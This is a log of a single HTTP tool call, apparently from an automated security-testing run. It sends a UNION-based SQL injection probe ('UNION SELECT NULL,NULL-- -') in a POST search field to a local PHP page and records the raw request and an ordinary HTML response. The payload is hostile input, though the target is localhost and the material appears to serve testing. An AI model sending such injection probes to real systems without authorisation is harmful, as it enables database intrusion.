# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Call ID**: 3EP0KN05n2wpiTnXDvkdFC4Hj1e

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: search=test' UNION SELECT NULL,NULL-- -
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (296 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 43
Content-Type: application/x-www-form-urlencoded

search=test%27+UNION+SELECT+NULL%2CNULL--+-
[info] remote 127.0.0.1:8081 is open
[info] dns: 170ns, connect: 222.995µs, server: 25.630938ms, total: 26.262635ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:296] saved to /home/djx/yakit-projects/temp/http-request-1983316523.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-4263800968.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 14:27:12 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
